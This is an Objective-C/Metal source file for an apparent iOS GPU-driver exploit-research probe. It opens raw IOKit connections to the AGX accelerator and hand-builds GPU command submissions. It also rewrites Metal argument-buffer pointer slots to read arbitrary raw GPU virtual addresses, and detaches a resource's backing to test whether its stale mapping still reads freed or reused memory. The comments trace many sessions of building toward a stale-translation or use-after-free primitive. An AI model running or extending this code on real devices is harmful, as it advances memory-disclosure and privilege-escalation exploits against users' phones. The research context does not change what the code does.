// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}


// ARGBUF_GVA — Session 21. The bottleneck was mis-stated by us.
//
// FIRST-PRINCIPLES REFRAME (external evidence, not guesswork):
//   "clean"      = property of WHERE THE COMMAND STREAM COMES FROM
//   "reads mem"  = property of WHERE THE DATA POINTER COMES FROM
// These are ORTHOGONAL. We kept hunting for one command id satisfying both,
// which is the same carrier-vs-property error corrected in Session 19.
//
// External fine-grained sources pulled this round:
//  - Kurt-228/ios27-research docs/agx_queue_execution.md §8.6 (final verdict):
//    a hand-built raw sel-25 stream can NEVER execute. The packed device
//    command stream grammar lives ONLY in the AGXMetal userland encoders;
//    the kext's parseAndValidate checks bounds/counters, not semantics.
//    => decoding id=2/id=4 layouts further is a dead end. Stop.
//  - Kurt-228 docs/agx_blit_stream.md: even Metal's blit COPY is a CDM compute
//    dispatch running the built-in MSL kernel copy_buffer; src/dst GPUVAs ride
//    in a driver table. So "a GPU command that reads memory" IS a compute pass.
//  - kevinisgoated24-spec/KernelResearch metal_fuzz.swift: Metal argument
//    buffers ENCODE GPU RESOURCE HANDLES = raw 64-bit buffer GPU VAs. A shader
//    reading through the argument buffer makes the GPU dereference those VAs.
//  - rowanwang67 runtime_validation/UAT_DEKKER...: sel 8 with inb+32 (requested
//    GVA) and inb+40 (length) non-zero triggers IOGPUResource::mapAtAddressLength
//    fixed-address mapping; they then read those fixed GVAs with GPU COMPUTE.
//    Accepted fixed-GVA window on p_uc: [0x1600000000, 0x8000000000), high
//    alignment (4GB multiples pass). sel 11 mode 5 = make-resident.
//
// => THE ANSWER: generate the command stream with the LEGAL Metal encoder
//    (so it executes cleanly), and supply the address by rewriting the
//    argument buffer's .pointer slot to our raw GVA (so it reads OUR address).
//    Two orthogonal properties satisfied by two different means. No new
//    kernel command id needed, no entitlement, no KRW.
//
// This probe PROVES the mechanism in stages, each with a hard gate:
//   P0  argument-buffer pointer slot really is a raw GPU VA (sentinel scan)
//   P1  baseline: shader reads through argBuf -> must return our own canary
//   P2  rewrite the slot to a SECOND buffer's VA -> must return THAT canary
//       (proves the GPU dereferences the slot value, not a cached binding)
//   P3  fixed-GVA raw resource via sel 8 (inb+32/+40), then rewrite slot to it
//       -> real GPU read of a raw fixed GVA, clean, no block replay.
// Every stage checks recoveryCount delta and command-buffer status.

static id<MTLComputePipelineState> gArgPSO;

static int setupArgPSO(void) {
    // Shader dereferences the pointer INSIDE the argument buffer.
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "struct Args { device const uint* p; };\n"
                     "kernel void rd(device Args& a [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = a.p[gid];\n"
                     "}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[gDev newLibraryWithSource:src options:nil error:&err];
    if(!lib){ logline("argPSO lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn=[lib newFunctionWithName:@"rd"];
    if(!fn) return -1;
    gArgPSO=[gDev newComputePipelineStateWithFunction:fn error:&err];
    if(!gArgPSO){ logline("argPSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Read N uints THROUGH the argument buffer into dst. Legal Metal submission.
static int argRead(id<MTLBuffer> argBuf, id<MTLBuffer> dst, NSUInteger n, int* outStatus){
    id<MTLCommandBuffer> cb=[gMQ commandBuffer];
    id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
    [en setComputePipelineState:gArgPSO];
    [en setBuffer:argBuf offset:0 atIndex:0];
    [en setBuffer:dst offset:0 atIndex:1];
    // make both the argBuf and dst resident; the TARGET is reached only via the
    // encoded pointer, which is exactly the mechanism under test.
    [en useResource:argBuf usage:MTLResourceUsageRead];
    NSUInteger tg=MIN((NSUInteger)64,n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    if(outStatus) *outStatus=(int)cb.status;
    return (cb.status==MTLCommandBufferStatusCompleted)?0:-1;
}

// DETACH_RACE — Session 27B. The swarm-56 decisive experiment, landed on T8150.
//
// External intelligence (generalized-mechanism search, this round):
//  * duper-cves report 51: sel 0x25 = resource_detach_backing, real handler on
//    table B (non gpu-restricted clients); chain lookup->owns_replaceable_backing
//    ->IOGPUMemory::detach->prepareFWUnmap->SPTM unmap. NO completion poll on
//    IOUAT side (their 52: pmap_iommu_unmap_internal zero barriers).
//  * report 54: their §5.1 "what would settle it, ranked": explicit detach via
//    raw selector + raw-address read; the MTL4 oracle is iOS 26+, but WE have
//    the argbuf .pointer GVA read (PROVEN, 256/256, S21/S24) which is the same
//    class of primitive. They never ran this combination; we can.
//  * swarm 56 Cell S/D: on iPhone16e the Metal-release trigger gave
//    deferred-teardown readings (magic ~1s then zero, no spray tag across 3200
//    held); attributed the ambiguity to the missing explicit-unmap trigger.
//
// Local static verification (this session):
//  * B-table sel 0x25 -> 0xa07ce80 thunk -> 0xa09c7e8 core (same shape as
//    swarm's 0xa06b4f8 on 24A435): lookup [x0+0x10] by u32 id, then
//    owns_replaceable_backing (0xa08be7c: OSDynamicCast sysmemory;
//    (flags&0x3fe000ff)==0x80; [res+0x30]==0), then IOGPUMemory::detach.
//  * Their Stage-1 recipe (how to pass the predicate): resource created via
//    sel 8 as kind-1 shmem-backed (IOGPUSysMemory), flags==0x80 family,
//    prepared-state < 4.
//
// Probe design (all legal; hardgates: control read, recoveryCount flat):
//  D1 create raw sel8 resource (natural GVA this time — no fixed address so it
//     lands like the 16e probe's s_new_resource), capture rid + GVA; verify
//     it is GPU-READABLE from the Metal ctx via argbuf before proceeding.
//     (Ctx isolation is the open question: if zero, we still measure via a
//     second raw-conn resource + sel19 submit? No — S22 proved raw ctx not
//     readable from Metal ctx. INSTEAD: the victim is a RAW resource, and the
//     reader is ALSO the argbuf on the Metal device. If zero persists, we fall
//     back to reading through the raw connection's own GVA space via a raw
//     sel19-submitted tiny compute — but that path was never proven. So D1 is
//     the gate that decides which way this round lands.)
//  D2 sel 0x25 {rid} — the explicit detach. Log kr.
//  D3 sample the stale GVA at +0/10/100/500/1000/2000/4000ms via argbuf read.
//     Post-detach mapping state per version: magic(=readable stale) /
//     zero(unmapped) / other(reused content).
//  D4 control: second resource NOT detached must stay readable throughout.

static int rdr(id<MTLBuffer> argBuf,uint8_t* ap,int off,uint64_t gva,
               id<MTLBuffer> dst,NSUInteger N,uint32_t can,int* h,int* z,int* o,int* st){
    *(uint64_t*)(ap+off)=gva;
    memset(dst.contents,0,N*sizeof(uint32_t));
    int ok=argRead(argBuf,dst,N,st);
    uint32_t* dp=(uint32_t*)dst.contents;
    int a=0,b=0,c=0;
    for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i];
        if(v==(can|i))a++; else if(v==0)b++; else c++;}
    *h=a;*z=b;*o=c; return ok;
}
static uint32_t mkRes(io_connect_t c,uint64_t* gvaOut,uint64_t* cpuOut){
    uint8_t rIn[0x100]={0};
    const uint8_t bb[]={0x00,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn,bb,sizeof(bb));
    uint64_t sz=0x40000;
    *(uint64_t*)(rIn+0x28)=sz;
    *(uint64_t*)(rIn+0x38)=sz; *(uint64_t*)(rIn+0x40)=sz; *(uint64_t*)(rIn+0x48)=sz;
    uint8_t rOut[0x200]={0}; size_t os=0x200;
    kern_return_t kr=IOConnectCallMethod(c,8,NULL,0,rIn,0x100,NULL,NULL,rOut,&os);
    *gvaOut=*(uint64_t*)rOut; *cpuOut=*(uint64_t*)(rOut+8);
    uint32_t rid=*(uint32_t*)(rOut+0x24);
    logline("mkRes(natural) kr=%#x gva=%#llx cpu=%#llx rid=%u\n",kr,
            (unsigned long long)*gvaOut,(unsigned long long)*cpuOut,rid);
    return rid;
}
static void run(void){
    NSString *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"detach_race.log"] UTF8String],"w");
    logline("DETACH_RACE begin — explicit sel0x25 detach + argbuf stale read\n");
    if(setupMetal()!=0||setupArgPSO()!=0){logline("setup fail\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    RawConn rc;
    if(!svc||openRaw(svc,&rc)!=0){logline("openRaw fail\n");fclose(lf);_exit(2);}
    if(svc)IOObjectRelease(svc);
    const NSUInteger N=64; const size_t BYTES=N*sizeof(uint32_t);
    const uint32_t MINE=0xAAAA0000u,VA=0x11110000u,VB=0x22220000u;
    MTLArgumentDescriptor* d=[MTLArgumentDescriptor argumentDescriptor];
    d.index=0; d.dataType=MTLDataTypePointer; d.access=MTLArgumentAccessReadOnly;
    id<MTLBuffer> ctrl=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> dst=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++)((uint32_t*)ctrl.contents)[i]=MINE|i;
    id<MTLBuffer> argBuf=[gDev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(argBuf.contents,0x55,64);
    id<MTLArgumentEncoder> ae=[gDev newArgumentEncoderWithArguments:@[d]];
    [ae setArgumentBuffer:argBuf offset:0];[ae setBuffer:ctrl offset:0 atIndex:0];
    uint8_t* ap=(uint8_t*)argBuf.contents;
    int off=0;for(int q=0;q<8;q++){if(*(uint64_t*)(ap+q*8)!=0x5555555555555555ULL){off=q*8;break;}}
    uint64_t ctrlGVA=*(uint64_t*)(ap+off);
    int h,z,o,st;
    rdr(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
    logline("GATE ctrl=%d rec=%llu\n",h,(unsigned long long)r0);
    if(h!=(int)N){fclose(lf);_exit(3);}
    // D1: two natural raw resources
    uint64_t g1=0,c1=0,g2=0,c2=0;
    uint32_t ridA=mkRes(rc.c,&g1,&c1);
    uint32_t ridB=mkRes(rc.c,&g2,&c2);
    if(c1) for(NSUInteger i=0;i<N;i++)((uint32_t*)c1)[i]=VA|i;
    if(c2) for(NSUInteger i=0;i<N;i++)((uint32_t*)c2)[i]=VB|i;
    rdr(argBuf,ap,off,g1,dst,N,VA,&h,&z,&o,&st);
    int readA=(h==(int)N);
    logline("D1 A gva=%#llx rid=%u readHit=%d zero=%d other=%d st=%d\n",
            (unsigned long long)g1,ridA,h,z,o,st);
    rdr(argBuf,ap,off,g2,dst,N,VB,&h,&z,&o,&st);
    int readB=(h==(int)N);
    logline("D1 B gva=%#llx rid=%u readHit=%d zero=%d other=%d st=%d\n",
            (unsigned long long)g2,ridB,h,z,o,st);
    if(!readA||!readB){
        logline("D1 VERDICT: raw resources NOT GPU-readable from Metal ctx (ctx isolation, S22-consistent).\n"
                "  => argbuf oracle cannot witness a detached raw resource on this device.\n"
                "  => explicit-detach experiment needs MTL4ArgumentTable (iOS26+) or sel19 raw compute: NOT AVAILABLE.\n"
                "  => record negative and stop.\n");
        uint64_t rz=readRecoveryCount();
        logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)rz,(long long)(rz-r0));
        fclose(lf);_exit(4);
    }
    // D2: explicit detach of A
    uint64_t in25[1]={ridA};
    kern_return_t kr=IOConnectCallMethod(rc.c,0x25&0xff,in25,1,NULL,0,NULL,NULL,NULL,NULL);
    logline("D2 sel0x25{ridA=%u} kr=%#x\n",ridA,kr);
    // D3: sample stale GVA of A
    const int ms[]={0,10,100,500,1000,2000,4000};
    int prev=0,firstZero=-1,firstOther=-1;
    for(int i=0;i<7;i++){
        int wait=ms[i]-prev;prev=ms[i];
        if(wait>0)usleep(wait*1000);
        rdr(argBuf,ap,off,g1,dst,N,VA,&h,&z,&o,&st);
        const char* tag=(h==(int)N)?"MAGIC(stale-live)":(z==(int)N)?"ZERO(unmapped)":"OTHER(reused?)";
        logline("D3 +%dms A hit=%d zero=%d other=%d st=%d %s\n",ms[i],h,z,o,st,tag);
        if(h!=(int)N&&firstZero<0&&z==(int)N)firstZero=ms[i];
        if(o>0&&firstOther<0){firstOther=ms[i];
            logline("★ D3 OTHER at +%dms — content changed after detach: possible reuse of freed PA\n",ms[i]);}
        rdr(argBuf,ap,off,g2,dst,N,VB,&h,&z,&o,&st);
        if(h!=(int)N){logline("D3 ctrl B broken +%dms stop\n",ms[i]);break;}
        uint64_t rc2=readRecoveryCount();
        if(rc2!=r0){logline("D3 ABORT recDelta=%lld\n",(long long)(rc2-r0));break;}
    }
    logline("D3 VERDICT firstZero=%dms firstOther=%dms\n",firstZero,firstOther);
    uint64_t rz=readRecoveryCount();
    logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)rz,(long long)(rz-r0));
    IOServiceClose(rc.c);
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
